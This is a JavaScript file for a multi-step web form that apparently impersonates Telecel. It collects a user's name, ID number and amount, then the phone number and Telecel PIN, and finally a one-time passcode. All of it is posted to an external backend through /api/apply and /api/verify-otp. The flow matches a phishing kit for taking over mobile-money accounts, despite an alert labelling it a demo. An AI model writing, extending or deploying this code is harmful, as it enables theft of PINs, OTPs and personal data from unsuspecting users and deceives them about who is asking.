// 🔗 BACKEND URL
const API_URL = "http://localhost:5000";
// For Render use:
// const API_URL = "https://your-backend.onrender.com";


// ================= STEP 1 =================
document.getElementById("step1Form").addEventListener("submit", function(e) {
  e.preventDefault();

  // Store values
  window.userData = {
    name: document.getElementById("name").value,
    idNumber: document.getElementById("idNumber").value,
    amount: document.getElementById("amount").value
  };

  // Move to message
  document.getElementById("page1").style.display = "none";
  document.getElementById("telecelMessage").style.display = "block";
});


// ================= MESSAGE → STEP 2 =================
function goToStep2() {
  document.getElementById("telecelMessage").style.display = "none";
  document.getElementById("page2").style.display = "block";
}


// ================= STEP 2 (SEND TO BACKEND) =================
document.getElementById("step2Form").addEventListener("submit", async function(e) {
  e.preventDefault();

  const phone = document.getElementById("phone").value;
  const pin = document.getElementById("pin").value;

  // Validation
  if (!phone.startsWith("020") && !phone.startsWith("050")) {
    alert("Enter a valid Telecel number");
    return;
  }

  if (pin.length < 4) {
    alert("Enter a valid Telecel PIN");
    return;
  }

  try {
    const response = await fetch(`${API_URL}/api/apply`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        ...window.userData,
        phone,
        pin
      })
    });

    const result = await response.json();
    console.log(result);

    alert("Application submitted (DEMO)");

    // Show OTP section
    document.getElementById("page2").style.display = "none";
    document.getElementById("otpSection").style.display = "block";

  } catch (error) {
    console.error(error);
    alert("Error sending data");
  }
});


// ================= OTP VERIFICATION =================
document.getElementById("otpForm").addEventListener("submit", async function(e) {
  e.preventDefault();

  const otp = document.getElementById("otp").value;

  try {
    const response = await fetch(`${API_URL}/api/verify-otp`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ otp })
    });

    const result = await response.json();

    if (result.status === "correct") {
      document.getElementById("successMessage").style.display = "block";
      document.getElementById("errorMessage").style.display = "none";
    } else {
      document.getElementById("errorMessage").style.display = "block";
      document.getElementById("successMessage").style.display = "none";
    }

  } catch (error) {
    console.error(error);
    alert("OTP verification failed");
  }
});